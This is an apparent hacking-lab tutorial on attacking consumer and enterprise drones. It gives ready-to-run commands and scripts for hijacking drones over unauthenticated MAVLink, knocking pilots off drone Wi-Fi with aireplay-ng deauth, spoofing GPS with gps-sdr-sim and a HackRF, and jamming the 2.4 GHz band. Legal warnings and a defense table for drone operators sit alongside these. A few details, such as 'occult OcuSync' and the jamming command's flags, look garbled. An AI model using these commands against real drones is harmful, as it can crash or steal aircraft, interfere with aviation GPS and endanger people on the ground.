# Drone Hacking — UAV Protocol Exploitation — Lab

## Overview

Consumer and enterprise drones (DJI, Parrot, Autel) communicate over Wi-Fi, Radio Frequency (RC), and GPS. They're vulnerable to deauth attacks, GPS spoofing, protocol hijacking, and flight controller exploitation. All labs against **your own drone**.

---

## 1. Drone Communication Protocols

| Protocol | Frequency | Range | Purpose |
|---|---|---|---|
| **RC** (PPM/SBUS) | 2.4 GHz, 900 MHz | 1-30 km | Flight control |
| **Wi-Fi** | 2.4/5 GHz | 100 m-1 km | FPV video, telemetry |
| **GPS** | 1.5 GHz | Global | Position hold, return-to-home |
| **MAVLink** | Over RC/Wi-Fi | Depends | Telemetry protocol |
| **DJI SDKK** | Wi-Fi/USB | — | DJI proprietary control |

---

## 2. MAVLink Protocol — Drone Telemetry

MAVLink is the most common drone communication protocol. It runs over serial, UDP, or TCP. All messages are unauthenticated by default.

### Common MAVLink messages

```
MAV_CMD_NAV_TAKEOFF — Arm and take off
MAV_CMD_NAV_LAND   — Land immediately
MAV_CMD_NAV_RETURN_TO_LAUNCH — Return home
MAV_CMD_DO_SET_SERVO — Control a servo
MAV_CMD_COMPONENT_ARM_DISARM — Arm/disarm motors
MAV_CMD_MISSION_START — Start mission
MAVLINK_MSG_ID_GPS_RAW_INT — GPS coordinates
MAVLINK_MSG_ID_ATTITUDE — Roll/pitch/yaw
```

### Scan for MAVLink on the network

```python
#!/usr/bin/env python3
# mavlink_scan.py
from pymavlink import mavutil
import socket

def scan_mavlink():
    """Scan local network for MAVLink telemetry streams"""
    for i in range(1, 255):
        ip = f"192.168.1.{i}"
        try:
            # MAVLink typically runs on UDP 14550
            conn = mavutil.mavlink_connection(f'udpin:{ip}:14550',
                                                source_system=1)
            msg = conn.recv_match(type='HEARTBEAT', timeout=1)
            if msg:
                print(f"MAVLink device found: {ip}:14550")
                print(f"  System: {msg.get_srcSystem()}")
                print(f"  Type: {mavutil.mavlink.enums['MAV_TYPE'][msg.type].description}")
            conn.close()
        except:
            pass
```

### Connect and control a drone via MAVLink

```python
#!/usr/bin/env python3
# mavlink_control.py — ONLY FOR YOUR OWN DRONE
from pymavlink import mavutil
import time

# Connect to drone's telemetry
master = mavutil.mavlink_connection('udpin:192.168.1.10:14550')
master.wait_heartbeat()
print("Connected to drone")

def arm_drone():
    """Arm the drone motors"""
    master.mav.command_long_send(
        master.target_system, master.target_component,
        mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM,
        0, 1, 0, 0, 0, 0, 0, 0)
    print("Armed!")

def takeoff(altitude=10):
    """Command takeoff to altitude in meters"""
    master.mav.command_long_send(
        master.target_system, master.target_component,
        mavutil.mavlink.MAV_CMD_NAV_TAKEOFF,
        0, 0, 0, 0, 0, 0, 0, altitude)
    print(f"Taking off to {altitude}m")

def goto_position(lat, lon, alt=10):
    """Fly to GPS coordinates"""
    master.mav.send(mavutil.mavlink.MAVLink_set_position_target_global_int_message(
        0, master.target_system, master.target_component,
        mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT,
        0b0000111111111000,
        int(lat * 1e7), int(lon * 1e7), alt,
        0, 0, 0, 0, 0, 0, 0, 0))
    print(f"Going to: {lat}, {lon}")

def return_home():
    """Command return to launch"""
    master.mav.command_long_send(
        master.target_system, master.target_component,
        mavutil.mavlink.MAV_CMD_NAV_RETURN_TO_LAUNCH,
        0, 0, 0, 0, 0, 0, 0, 0)
    print("Returning home")

def land():
    """Land immediately"""
    master.mav.command_long_send(
        master.target_system, master.target_component,
        mavutil.mavlink.MAV_CMD_NAV_LAND,
        0, 0, 0, 0, 0, 0, 0, 0)
    print("Landing!")
```

---

## 3. Deauth Attack on Drone Wi-Fi

Consumer drones (DJI, Parrot, etc.) use Wi-Fi for video feed and control. A deauth attack disconnects the pilot.

```bash
# Set Wi-Fi adapter to monitor mode
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up

# Find the drone's Wi-Fi network
sudo airodump-ng wlan0

# Deauth the drone (disconnect pilot)
sudo aireplay-ng -0 10 -a DRONE_BSSID -c PILOT_MAC wlan0
```

After deauth, some drones enter "hover" mode (waiting for reconnection). Others initiate return-to-home.

---

## 4. GPS Spoofing

Send fake GPS signals to redirect the drone. Drone thinks it's somewhere else and flies there.

### Hardware setup

```bash
# Need an SDR (Software Defined Radio) — HackRF, PlutoSDR, BladeRF
# GPS L1 frequency: 1575.42 MHz
# Generate fake GPS signals with gps-sdr-sim

git clone https://github.com/osqzss/gps-sdr-sim.git
cd gps-sdr-sim
make

# Generate GPS data for a fake location
./gps-sdr-sim -e brdc3540.14n -l 40.7128,-74.0060,100  # Fake NYC coordinates

# Transmit via HackRF
hackrf_transfer -t gpssim.bin -f 1575420000 -s 2600000 -a 1 -x 47
```

### Effect on drone

```bash
# Drone receives fake GPS
# If drone is in "position hold" mode, it tries to correct to fake position
# If drone is in "return to home", it flies toward the fake home coordinates
# Drone may crash, fly away, or land at attacker's chosen location

# At minimum, drone loses GPS lock and enters "ATTI" (attitude) mode
# In ATTI mode, drone drifts with wind — harder to control
```

---

## 5. DJI Drone Protocol Analysis

DJI drones use a proprietary protocol (occult OcuSync/Lightbridge) that's encrypted but has known vulnerabilities.

### DJI SDK exploitation

```python
#!/usr/bin/env python3
# dji_exploit.py — DJI protocol analysis
# DJI WiFi-based drones (Tello, Spark) use simpler protocols

# DJI Tello — Wi-Fi direct, no encryption
# Commands over UDP on port 8889:

import socket

tello = ("192.168.10.1", 8889)
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

# Send commands
commands = [
    "command",       # Enter SDK mode
    "takeoff",       # Take off
    "cw 90",         # Rotate 90° clockwise
    "forward 50",    # Fly forward 50cm
    "land",          # Land
    "speed 100",     # Set speed
    "battery?",      # Check battery
    "height?",       # Check height
]

for cmd in commands:
    sock.sendto(cmd.encode(), tello)
    response, addr = sock.recvfrom(1024)
    print(f"{cmd}: {response.decode()}")
```

---

## 6. Drone RF Jamming

Jamming the RC frequency (2.4 GHz) causes the drone to lose control signal.

```bash
# WARNING: Jamming is illegal in most countries
# Only for educational understanding

# RF jamming with an SDR:
# Transmit wideband noise on 2.4 GHz
hackrf_transfer -r /dev/zero -f 2400000000 -s 20000000 -a 1 -x 47

# When RC link is lost, drones usually:
# 1. Hover for 5-10 seconds (waiting for reconnection)
# 2. Initiate Return-to-Home (RTH)
# 3. Land if RTH fails
```

---

## 7. Full Lab Script

```bash
#!/bin/bash
# Drone hacking lab

echo "========================================="
echo "Drone Hacking Lab"
echo "========================================="
echo "WARNING: Only test on your own drone!"
echo "         GPS spoofing and jamming are illegal"
echo ""

# 1. Check for drone connections
echo "[1] Scanning for MAVLink telemetry..."
python3 -c "
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
s.bind(('', 14550))
s.settimeout(5)
try:
    data, addr = s.recvfrom(1024)
    print(f'  MAVLink traffic from: {addr}')
except:
    print('  No MAVLink traffic detected')
finally:
    s.close()
" 2>/dev/null

# 2. Check for drone Wi-Fi
echo ""
echo "[2] Scanning for drone Wi-Fi networks..."
sudo iw dev wlan0 scan 2>/dev/null | grep -E "SSID|freq" | head -10 || \
  echo "  Run: sudo iw dev wlan0 scan | grep -E 'SSID|freq'"

# 3. Install MAVLink tools
echo ""
echo "[3] Installing MAVLink tools..."
pip install pymavlink 2>/dev/null | tail -1

# 4. Drone protocol reference
echo ""
echo "[4] MAVLink common commands:"
echo "  Arm:               MAV_CMD_COMPONENT_ARM_DISARM"
echo "  Takeoff:           MAV_CMD_NAV_TAKEOFF"
echo "  Land:              MAV_CMD_NAV_LAND"
echo "  Return home:       MAV_CMD_NAV_RETURN_TO_LAUNCH"
echo "  Go to GPS:         SET_POSITION_TARGET_GLOBAL_INT"

# 5. Wi-Fi attack reference
echo ""
echo "[5] Wi-Fi attacks on drone:"
echo "  Deauth:        aireplay-ng -0 10 -a DRONE_BSSID wlan0"
echo "  Scan modes:    airodump-ng wlan0"
echo "  Monitor mode:  iw dev wlan0 set type monitor"

# 6. Defense recommendations
echo ""
echo "[6] Defending your drone:"
echo "  Use MAVLink2 (signing enabled)"
echo "  Enable drone's geofence (limits escape range)"
echo "  Set RTH altitude higher than obstacles"
echo "  Use encrypted control link (OcuSync 3+)"
echo "  Update firmware (DJI patches GPS spoof detection)"
echo "  Set failsafe: RTH on signal loss (not hover)"

echo ""
echo "[+] Lab complete."
```

---

## Drone Hacking Tools

| Tool | Purpose |
|---|---|
| **MAVLink/PyMAVLink** | Control drones via MAVLink protocol |
| **Mission Planner** | Ground control station (GCS) |
| **QGroundControl** | Open-source GCS |
| **Aircrack-ng** | Deauth drone Wi-Fi |
| **GPS-SDR-SIM** | GPS spoofing signal generation |
| **HackRF / BladeRF** | SDR for GPS/RF attacks |
| **UAV-Hacking-Toolkit** | DJI exploit framework |

---

## Defense for Drone Operators

| Threat | Defense |
|---|---|
| MAVLink hijacking | Use MAVLink2 with message signing |
| Wi-Fi deauth | Use non-Wi-Fi RC link (OcuSync, ExpressLRS) |
| GPS spoofing | IMU fusion + GPS validation (DJI does this) |
| RF jamming | Frequency hopping (OcuSync), failsafe RTH |
| Telemetry sniffing | Encrypted telemetry (AES-256 in DJI) |
| SD card theft | Encrypt SD card, remote wipe |

---

## Legal & Security Notes

- **Intercepting drone communications** is illegal without the operator's consent
- **GPS spoofing** violates FCC regulations and can interfere with aviation
- **RF jamming** is illegal in virtually all countries
- **MAVLink has no authentication by default** — any device on the network can send commands
- **Most consumer drones have failsafes** — they land or RTH when control is lost
- After this lab: understand why the DJI OcuSync protocol was reverse engineered — security through obscurity doesn't work
